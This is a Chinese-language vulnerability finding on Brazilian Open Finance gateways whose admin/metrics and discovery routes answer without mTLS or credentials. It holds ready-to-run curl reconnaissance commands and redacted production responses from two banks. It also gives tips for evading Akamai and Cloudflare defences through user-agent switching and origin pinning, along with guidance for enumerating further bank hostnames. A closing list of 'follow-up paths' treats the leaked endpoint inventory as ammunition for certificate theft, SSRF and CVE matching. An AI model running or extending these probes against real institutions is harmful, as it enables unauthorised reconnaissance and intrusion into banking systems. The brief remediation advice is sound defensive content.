# Open Finance（BCB）网关 admin/metrics + discovery/* 未授权读取

## 漏洞点
同一域名下，网关把「业务 API」和「运维面」放在一起：

| 路由 | 期望鉴权 | 实际 |
|---|---|---|
| `/open-banking/<api>/<version>/...`（业务面） | mTLS 客户端证书 | 401 MTLS failure ✅ |
| `/open-banking/admin/v2/metrics`（统计面） | mTLS / key-auth | **200 裸奔** ❌ |
| `/open-banking/discovery/v2/status`（可用性） | mTLS | **200 裸奔** ❌ |
| `/open-banking/discovery/v2/outages`（故障公报） | mTLS | **200 裸奔** ❌ |

即：admin 与 discovery 这两组运维路由漏配了 mTLS/鉴权插件。**不是网关整体 mTLS 失效**，
业务面的 401 恰好证明了这一点。

## 复现（curl，零证书零凭据）
```bash
HOST=openfinance.<bank>.com.br      # 换成目标 Open Finance 域名

# 0) 先看是否 CDN 前置（决定能否直连）
dig +short $HOST CNAME
#   → k8s-infra-*kong*.elb.sa-east-1.amazonaws.com 之类：无 CDN，直连即可

# 1) admin 统计面：零证书直取
curl -sk --noproxy '*' -A "Mozilla/5.0" -D metrics.hdr \
     "https://$HOST/open-banking/admin/v2/metrics" -o metrics.json
head -20 metrics.hdr
# HTTP/2 200
# content-type: application/json; charset=utf-8
# x-kong-proxy-latency: 1
# content-length: 18296

jq -r '.data[] | [.endpoint, (.invocations//"-"), (.averageResponse//"-"), (.errors//"-")] | @tsv' metrics.json | sort

# 2) discovery 运维面
curl -sk --noproxy '*' "https://$HOST/open-banking/discovery/v2/status"  -o status.json  -w '%{http_code} %{size_download}\n'
curl -sk --noproxy '*' "https://$HOST/open-banking/discovery/v2/outages" -o outages.json -w '%{http_code} %{size_download}\n'

# 3) 对照组：业务端点必须 401 mTLS
for p in accounts/v2/accounts \
         variable-incomes/v1/investments \
         customers/v2/personal/customers; do
  curl -sk --noproxy '*' -o /dev/null -w "%{http_code} $p\n" \
       -A "Mozilla/5.0" "https://$HOST/open-banking/$p"
done
```

## 实测回显（脱敏）

### ① admin/metrics（生产环境，finding 1180 / 2026-11-13 12:22–12:25 UTC）
```
GET /open-banking/admin/v2/metrics HTTP/2
Host: openfinance.<bank>.com.br
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) ... Chrome/131.0.0.0
```
```
HTTP/2 200
content-type: application/json; charset=utf-8
x-kong-proxy-latency: 1
content-length: 18296

{"data":[
  {"endpoint":"https://openfinance.<bank>.com.br/open-banking/variable-incomes/v1/investments",
   "invocations":{"currentDay":5619,"previousDays":[...]},
   "averageResponse":{"currentDay":77}, ...},
  ...
]}
```
共 **25 条**真实生产业务端点，字段含 `endpoint` / `invocations.currentDay`（当日调用量） /
`invocations.previousDays`（7 日历史）/ `averageResponse` / 峰值 TPS / 错误与拒绝数。
端点族覆盖：`variable-incomes/v1`、`funds/*`、`treasure-titles/*`、`bank-fixed-incomes/*`、
`enrollments/*`、`accounts/v2`、`consents/v3`、`payments/v5` 等。

### ② discovery/v2/status
```
HTTP/2 200        (912 B)
{"data":{"status":[{"code":"PARTIAL_FAILURE", ..., "unavailableEndpoints":["/open-banking/accounts/v2/accounts", ...]}]},
 "meta":{"totalRecords":1}}
```

### ③ discovery/v2/outages
```
HTTP/2 200        (354 B)
{"data":[],"links":{"self":".../open-banking/discovery/v2/outages?page=1&page-size=25"},
 "meta":{"totalRecords":0}}
```

### ④ 对照组（同域名、无客户端证书）
```
401  accounts/v2/accounts
401  variable-incomes/v1/investments
→ {"error":"invalid_client","error_description":"MTLS failure: client certificate not provided"}
```
（部分部署为 `{"errors":[{"code":"invalid_client","title":"MTLS failure: ..."}]}`，按 `MTLS failure`
字样判，别绑死 JSON 结构。）

结论：mTLS 在生产整体**没有**失效，只是 admin 与 discovery 两组运维路由跳过了鉴权插件。

## 第二实例（另一家银行，2026-11-14 复核）：openbanking.* 命名 + 生产/预发双环境

同一 BCB 规范下的另一种域名形态，**不要只找 openfinance.***：

- 生产：`openbanking.api.<bank>.com.br`
- homologação：`openbanking-h.api.<bank>.com.br`（`-h` 后缀是常见预发命名）

两台的 `/open-banking/admin/v2/metrics` 均匿名 200 application/json：

```bash
curl -sk --noproxy '*' -H 'Accept: */*' \
  -A 'Mozilla/5.0 (iPhone; CPU iPhone OS 16_0 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148 Safari/604.1' \
  'https://openbanking.api.<bank>.com.br/open-banking/admin/v2/metrics' -o metrics.json
```

实测回显（脱敏）：
```
HTTP 200
content-type: application/json
{"data":[{...}],"meta":{"totalRecords":112,"totalPages":5}}
```

单条 item 结构（本实现字段名与上面的 Kong 实现略有差异）：
```json
{
  "endpoint":"https://openbanking.api.<bank>.com.br/open-banking/admin/v2/metrics",
  "invocations":{"currentDay":77,"previousDays":[66,78,150,61,52,53]},
  "peakTps":{"currentDay":7, "...":"..."},
  "errors":{"...":"..."},
  "availability":{"uptime":{"generalUptimeRate":"0.997860"}}
}
```

- 112 条 endpoint 覆盖 products-services(12)/channels(9)/credit-cards-accounts(7)/enrollments(7)/
  accounts(6)/customers(6)/consents(4)/automatic-payments(2) 等 25 个 API family，
  并含 `trust-*.api.<bank>.com.br` 这类真正走 mTLS 的业务地址。
- 同 host 的 `/open-banking/discovery/v2/status` 亦匿名 200。
- 对照：同一机构还有 `open.api.<bank>` / `open-h.api.<bank>` 网关，同路径 **404** —— 说明
  admin/discovery 只挂在 openbanking 网关这一层；404 与 200 的分布本身就是「网关入口枚举」线索。
- **UA 影响边缘策略**：本实例前置 Akamai，用移动端 Safari UA 才稳定 200（桌面/空 UA 可能被挑战）。
  换 UA 前后都要校验 content-type + JSON 可解析，不要拿 200 数量下结论。

## 稳定性与误报排除
- 连续 3 次 200 且 JSON 可解析才算定性成立；中间偶发 SSL EOF 属前置负载抖动，隔 2–3s 重试。
- **200 + text/html** = SPA 回落，不是命中（必须校验 `content-type: application/json`）。
- 本机挂系统代理必须 `--noproxy '*'`，否则会拿到代理页假 200。
- 若 DNS 解析到 Cloudflare/Akamai，403/挑战页为 CDN 拦截，先找源站（`--resolve` 钉 ELB IP）或换移动端 UA。

## 判据小结
| 现象 | 结论 |
|---|---|
| 200 + application/json + `{"data":[{"endpoint":...` | 命中，admin 面未授权 |
| 200 + `{"data":{"status":[...]}}` | 命中，discovery 面未授权 |
| 401 `MTLS failure: client certificate not provided` | 该路由已保护（对照基线） |
| 200 但 text/html | 未命中，路径回落 |
| 403 / CF 挑战页 / Akamai 挑战 | 前置 CDN/WAF 拦截，试 --resolve 钉源站或换 UA |
| 404（在 open.api / open-h.api 上） | 该网关不承载 admin 面，换 openbanking.* 再试 |

## 影响
- 泄露内部全量 API 拓扑：api 名 / 版本 / 路径模板（含 `{consentId}` 这类参数位）
- 泄露各端点当日/7 日调用量、平均响应、峰值 TPS、错误/拒绝数 → 可判断哪些业务在真跑、
  哪些是空壳/测试面，并挑流量高峰/错误高峰的窗口
- discovery/status 的 `unavailableEndpoints` 反推当前维护/降级中的端点（进攻窗口）
- 便于攻击者据实定位受 mTLS 保护的受信任面，为后续证书获取 / SSRF 中继 / 内网直连提供精确目标

## 修复建议
在 admin 与 discovery 路由上挂 `mtls-auth`（或 `key-auth` / `ip-restriction`）插件；
运维面不应与业务 API 共用公网域名，至少收进内网或独立入口。

## 后续可用路径
1. 按端点清单逐个无证书试打，筛其它同样漏配的内控面（admin/v1、discovery/v1、其它 `/admin/*`）；
2. 记录版本号（v3/v5/v2/v1 混布），日后若有对应 CVE 或版本面缺陷可直接对上；
3. 该清单是后续拿到 client certificate / keystore 或找到 SSRF 后的「弹药目录」。